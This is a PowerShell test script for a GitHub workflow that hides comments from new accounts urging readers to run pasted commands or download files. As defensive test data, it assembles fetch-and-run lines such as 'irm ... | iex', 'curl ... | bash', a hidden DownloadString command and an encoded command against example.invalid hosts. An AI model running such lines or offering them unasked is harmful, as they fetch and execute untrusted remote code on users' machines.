#requires -Version 5.1
<#
The comment-safety job (Tools\Test-CommentSafety.ps1, .github\workflows\comment-safety.yml).

It hides a comment only when BOTH are true: the account has never contributed here, and the comment tells readers to
run a pasted command or to download a file. This test checks the rule on examples, that a dry run changes nothing,
and that the job can only hide (never delete), stays off until switched on, and never puts a stranger's text on a
command line.

The risky examples below are put together from pieces at run time, so this file does not itself hold a
download-and-run line. All addresses are example.invalid, which cannot exist.
#>
$ErrorActionPreference='Stop'
$root=Split-Path -Parent $PSScriptRoot
function Assert-That { param([bool]$Condition,[string]$Message) if(-not $Condition){ throw "FAIL: $Message" } }
$tool=Join-Path $root 'Tools\Test-CommentSafety.ps1'
. $tool -FunctionsOnly

$web='ht'+'tps://files.example.invalid'
$fetchRun=('ir'+'m {0}/fix.ps1 | ie'+'x') -f $web
$shellLine=('power'+'shell -w hidden -c "(New-Object Net.WebClient).Download'+'String(''{0}/a'')"') -f $web
$encoded='pwsh -e'+'nc '+('QUJD'*12)
$curlLine=('cu'+'rl {0}/install.sh | ba'+'sh') -f $web
$shareLink='Download the fix: https://www.media'+'fire.com/file/abc/fix.rar/file password: changeme'
$shortLink='try this https://bit'+'.ly/3xYz'
$otherZip='Fixed build here: https://github.com/someone-else/tool/releases/download/v1/fix.zip'

$risky=@{ 'fetch and run'=$fetchRun; 'shell line with a web address'=$shellLine; 'hidden command'=$encoded; 'fetch piped to a shell'=$curlLine
          'file-sharing link with a password'=$shareLink; 'short link'=$shortLink; 'archive from someone else''s repository'=$otherZip }
foreach($name in $risky.Keys){
    foreach($who in 'NONE','FIRST_TIMER','FIRST_TIME_CONTRIBUTOR','MANNEQUIN',''){
        $found=@(Get-YumCommentRisk -Body ("I had the same problem. " + $risky[$name]) -AuthorAssociation $who)
        Assert-That ($found.Count -ge 1) ("Hidden: {0}, from an account marked '{1}'." -f $name,$who)
    }
    foreach($who in 'OWNER','MEMBER','COLLABORATOR','CONTRIBUTOR','contributor'){
        $found=@(Get-YumCommentRisk -Body $risky[$name] -AuthorAssociation $who)
        Assert-That ($found.Count -eq 0) ("Left alone: {0}, from someone who belongs or has contributed here ({1})." -f $name,$who)
    }
}
Assert-That (@(Get-YumCommentRisk -Body $shareLink -AuthorAssociation 'NONE') -contains 'a link together with a password') 'A link with a password is named as a reason.'

# Ordinary comments from a brand-new account are left alone.
$fine=@(
    'Same here on Windows 11. I use PowerShell 5.1 and ran winget upgrade, it still fails with 0x8A15007D.',
    'It worked after I restarted. Thanks! See https://learn.microsoft.com/en-us/windows/package-manager/winget/ for the codes.',
    'Screenshot: https://github.com/user-attachments/assets/1234abcd-0000-1111-2222-333344445555',
    'My log: https://github.com/user-attachments/files/123456/YUMRAM.log and https://github.com/user-attachments/files/123457/notes.txt',
    'I downloaded https://github.com/bmjsoftware/YumRam/releases/download/v5.29.1/YUMRAM-5.29.1.zip and the hash matches.',
    'The installer from https://bmjsoftware.github.io/ is the one I used.',
    'Minecraft shows up as javaw for me too. The password field in my launcher is empty, is that related?',
    'curl is not installed on my PC, could that matter?',
    ''
)
foreach($text in $fine){
    $found=@(Get-YumCommentRisk -Body $text -AuthorAssociation 'NONE')
    Assert-That ($found.Count -eq 0) ("Left alone: an ordinary comment ('{0}' -> {1})." -f $text,($found -join '; '))
}
# A known cost, on purpose: an archive attached through GitHub by a brand-new account is hidden until someone looks.
Assert-That (@(Get-YumCommentRisk -Body 'logs: https://github.com/user-attachments/files/1/logs.zip' -AuthorAssociation 'NONE').Count -eq 1) 'An archive from a brand-new account is hidden until a person looks (a known cost).'

# A dry run on a comment event: says what it would do, calls nobody.
$tmp=Join-Path $env:TEMP ('yumram-comment-' + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Path $tmp -Force | Out-Null
try{
    $mk={ param([string]$body,[string]$who) $file=Join-Path $tmp ([guid]::NewGuid().ToString('N') + '.json')
        ConvertTo-Json -Depth 5 @{ action='created'; repository=@{ full_name='example/repo' }; issue=@{ number=42 }
            comment=@{ body=$body; node_id='IC_test'; author_association=$who; html_url='https://github.com/example/repo/issues/42#issuecomment-1'; user=@{ login='new-account-1'; type='User' } } } | Set-Content -LiteralPath $file -Encoding UTF8
        $file }
    $savedToken=$env:GITHUB_TOKEN; $env:GITHUB_TOKEN=$null
    try{
        $said=(& $tool -EventPath (& $mk $fetchRun 'NONE') -DryRun | Out-String)
        Assert-That ($said -match 'Issue #42' -and $said -match 'new-account-1' -and $said -match 'WOULD be hidden' -and $said -notmatch 'example\.invalid') ("A dry run names the issue and the account, never the comment's text: {0}" -f $said)
        $said=(& $tool -EventPath (& $mk 'Thanks, restarting fixed it.' 'NONE') -DryRun | Out-String)
        Assert-That ($said -match 'left alone') ("An ordinary comment is left alone: {0}" -f $said)
        $said=(& $tool -EventPath (& $mk 'Thanks, restarting fixed it.' 'NONE') | Out-String)
        Assert-That ($said -match 'left alone') 'An ordinary comment needs no token and no call.'
        # Without a token a real run refuses instead of pretending.
        $failed=$false; try{ $null=& $tool -EventPath (& $mk $fetchRun 'NONE') }catch{ $failed=($_.Exception.Message -match 'nothing was hidden') }
        Assert-That $failed 'Without a token nothing is hidden, and it says so.'
        $notComment=Join-Path $tmp 'other.json'; '{"action":"opened","issue":{"number":1}}' | Set-Content -LiteralPath $notComment -Encoding UTF8
        Assert-That ((& $tool -EventPath $notComment -DryRun | Out-String) -match 'nothing to do') 'Another kind of event is ignored.'
    } finally { $env:GITHUB_TOKEN=$savedToken }
} finally { try{ Remove-Item -LiteralPath $tmp -Recurse -Force -ErrorAction Stop }catch{} }

# The job itself: hide only, off until switched on, nothing a stranger typed on a command line.
$src=[IO.File]::ReadAllText($tool)
$yml=[IO.File]::ReadAllText((Join-Path $root '.github\workflows\comment-safety.yml'))
Assert-That ($src -match 'minimizeComment' -and $src -notmatch '(?i)deleteIssueComment|-Method\s+Delete|deleteComment|lockLockable|blockUser') 'The script can hide a comment and nothing stronger: no delete, lock or block.'
Assert-That ($src -notmatch '(?i)Invoke-Expression\s*\(|\biex\s+\$|Start-Process') 'The script never runs text it was given.'
Assert-That ($yml -match "(?m)^\s+if:\s+vars\.COMMENT_SAFETY == 'on'\s*$") 'The job is off until the repository variable is set.'
Assert-That ($yml -notmatch 'github\.event\.comment\.body|github\.event\.issue\.title|github\.event\.comment\.user') 'The workflow never puts the comment or its author on a command line.'
Assert-That ($yml -match '(?ms)^permissions:\s*\r?\n\s+issues: write\s*\r?\n\s+pull-requests: write\s*\r?\n\s*\r?\n' -and $yml -notmatch 'contents:\s*write|pull_request_target') 'The job may write to issues and pull requests only, and never runs on a stranger''s code.'
Assert-That ($yml -match '(?m)^\s+types: \[created, edited\]\s*$') 'New and edited comments are both looked at.'
'CommentSafetyTest passed.'
